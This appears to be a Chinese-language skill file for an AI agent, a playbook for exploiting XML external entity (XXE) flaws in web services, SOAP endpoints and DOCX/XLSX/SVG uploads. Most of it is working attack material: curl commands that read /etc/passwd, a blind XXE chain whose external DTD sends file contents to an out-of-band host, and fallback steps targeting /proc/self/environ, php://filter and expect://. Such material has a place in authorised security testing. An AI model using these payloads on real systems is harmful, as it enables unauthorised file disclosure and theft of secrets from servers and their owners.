---
name: rift-xxe
description: XXE：XML 外部实体、盲 XXE、文件读取与 OAST 外带。目标接受 XML/SOAP，或上传 DOCX/XLSX/SVG 这类 XML 容器时。不用：纯 JSON 接口且不接受 XML、反序列化。
metadata:
  author: wzzbl
  parent: rift-web
  tags: [rift, leaf, rift-web]
  keys: ["XXE", "XML", "外部实体", "DTD", "SVG", "DOCX"]
---

# rift-xxe · XXE

XML 外部实体、盲 XXE、文件读取与 OAST 外带。

**父技能**：`rift-web`　｜　**关键词**：XXE、XML、外部实体、DTD、SVG、DOCX

## 作业四步

1. **定位** —— 先找 XML 入口：Content-Type、SOAP 路径、文件上传、JSON→XML 转换。
2. **最小动作** —— 先读本地文件确认回显；无回显转参数实体 + 外部 DTD 做 OAST。
3. **判定** —— 交入口请求、读取内容或回连、DTD 外带链、解析器类型。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 入口 | 判据 | 下一步 |
| --- | --- | --- |
| `application/xml` / `text/xml` | 解析错误/回显变化 | 基础实体读取 |
| SOAP（`/ws/`、`/soap/`、`?wsdl`） | Envelope 被解析 | 实体放进 body 可回显处 |
| 文件上传 DOCX/XLSX/SVG | 内容被解析 | 改 XML 部件或 SVG 实体 |
| JSON 接口 | 改 `Content-Type: application/xml` 仍接受 | 隐式 XXE |
| 参数像 XML 字符串 | 报错含解析器名 | 直接注入 DOCTYPE |

## 最小可执行串

```bash
# 基础文件读取
curl -sS -X POST 'TARGET/ENDPOINT' -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
XML

# 盲 XXE：外部 DTD + OAST
curl -sS -X POST 'TARGET/ENDPOINT' -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % dtd SYSTEM "http://OAST_DOMAIN/e.dtd"> %dtd;]>
<root><data>&send;</data></root>
XML
```

外部 DTD（放 OAST 上）：

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://OAST_DOMAIN/?d=%file;'>">
%all;
```

## 判据

- `hit`：响应里出现文件内容；或 OAST 收到带内容的回连
- 盲 XXE：先证明外部 DTD 被拉取（OAST 收到 `.dtd` 请求），再证明内容被带出
- 假点：XML 解析器禁用了外部实体（返回正常但无回显/无回连）
- 只报解析错误不算；记录解析器与错误原文

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 实体被转义/忽略 | 换入口：文件上传、SOAP、JSON→XML |
| 外部 DTD 拉不到 | 检查出网；改用参数实体 + 本地 DTD |
| 有回显但读不到文件 | 换协议/路径，试 `/proc/self/environ`、应用配置 |
| PHP 环境 | 试 `php://filter`、`expect://`（若启用） |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `TARGET` | 目标地址或主机（fixture） |
| `ENDPOINT` | 接口路径 |
| `PARAM` | 参数名 |
| `OAST_DOMAIN` | 带外域名 |

## 引用

正文只留决策与判据；细节按需 Read，不进常驻上下文。

- `references/payloads.md`
- `references/blind.md`

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
